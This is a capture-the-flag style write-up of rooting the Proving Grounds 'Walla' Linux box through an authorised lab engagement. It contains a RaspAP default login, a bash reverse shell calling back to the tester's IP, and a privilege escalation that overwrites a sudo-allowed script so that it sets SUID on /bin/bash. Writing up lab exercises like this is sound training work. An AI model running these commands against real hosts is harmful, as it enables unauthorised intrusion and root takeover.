---
title: Walla
parent: Boxes
---

# Walla
{: .no_toc }

**Platform:** Proving Grounds · **OS:** Linux · **Difficulty:** Intermediate

Root came down to three things: a service hiding on a non-standard port, a web app shipping with documented default credentials, and a root-run script sitting in a writable location.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> This is a machine I was authorised to attack on the Proving Grounds lab network. Nothing here should be run against a host you don't own or have explicit permission to test.

## Recon

The first scan came back almost empty — nothing useful on the common ports. The lesson: **don't trust a default scan on this box.** A full-range scan is what turned up the real service.

```bash
export TARGET=<walla-ip>
export LHOST=192.168.45.152   # my tun0 / VPN address

# First pass found nothing I could use, so scan every port
nmap -p- -sT -T4 -v --open $TARGET
# -> 8091/tcp open

# Re-scan the interesting port in depth
nmap -p 8091 -sC -sV $TARGET
```

Port **8091** was serving a **RaspAP** web interface — the admin panel for a Raspberry Pi access-point project.

{: .lesson }
> An "empty" first scan usually means the service is on an odd port. Run `nmap -p-` before concluding a box is firewalled or dead.

## Foothold

### Default credentials

RaspAP ships with a well-known default login, documented in its own project README:

```
admin : secret
```

That worked straight away. Once inside, the admin UI exposed a **console / terminal tab** — the app lets an authenticated admin run commands on the host. That's all the foothold I needed.

### Reverse shell

With a listener up on my machine:

```bash
# on my attacking box
nc -lvnp 42042
```

I ran this in the web console tab:

```bash
bash -c 'bash -i >& /dev/tcp/192.168.45.152/42042 0>&1'
```

A shell came back as **`www-data`**.

{: .tip }
> A web app with a built-in "console", "terminal" or "diagnostics → run command" feature is a foothold in itself once you're authenticated. Check for default or reused credentials before reaching for an exploit.

## Privilege escalation

First thing on any Linux shell — what can this user run as root?

```bash
sudo -l
```

```text
Matching Defaults entries for www-data on walla:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User www-data may run the following commands on walla:
    (ALL) NOPASSWD: /sbin/ifup
    (ALL) NOPASSWD: /usr/bin/python /home/walter/wifi_reset.py
    (ALL) NOPASSWD: /bin/systemctl start hostapd.service
    (ALL) NOPASSWD: /bin/systemctl stop hostapd.service
    (ALL) NOPASSWD: /bin/systemctl start dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl stop dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl restart dnsmasq.service
```

The one that stands out:

```text
(ALL) NOPASSWD: /usr/bin/python /home/walter/wifi_reset.py
```

I can run **`python` against a script in `/home/walter/`** as root, no password. The trick isn't the Python binary — it's that the *script itself* lives in a directory `www-data` can write to. So I don't need to exploit anything in the original script; I just replace it.

### Swap the script

Keep the original around (tidy, and reversible), then drop in my own:

```bash
cd /home/walter
mv wifi_reset.py wifi_reset_old.py

cat > wifi_reset.py <<'EOF'
import os
os.system("chmod +s /bin/bash")
EOF
```

That sets the **SUID bit on `/bin/bash`**. Then trigger it through the allowed `sudo` rule:

```bash
sudo /usr/bin/python /home/walter/wifi_reset.py
```

### Cash it in

With `/bin/bash` now SUID-root, `-p` keeps the elevated privileges instead of dropping them:

```bash
bash -p
id
# uid=33(www-data) gid=33(www-data) euid=0(root) ...
```

**Rooted.**

{: .lesson }
> A `sudo` rule that points at a script in a **writable path** is game over — it doesn't matter what the script originally does. Always check the ownership and permissions of *the file* a privileged command runs, not just the command. `ls -l /home/walter/wifi_reset.py` tells you everything.

## Reflection

| What | Takeaway |
|:-----|:---------|
| Recon | The default `nmap` scan lied. `-p-` is not optional. |
| Foothold | Known software → look up its default creds and built-in features first. |
| Privesc | The vulnerability was the **location** of the `sudo` script, not its contents. |

**What I'd do faster next time:** jump straight to a full port scan when the quick scan looks bare, and read the `sudo -l` output for *writable targets* before anything else.

**Cleanup I'd remember on a real engagement:** restore the original script (`mv wifi_reset_old.py wifi_reset.py`) and remove the SUID bit (`chmod -s /bin/bash`) when done.
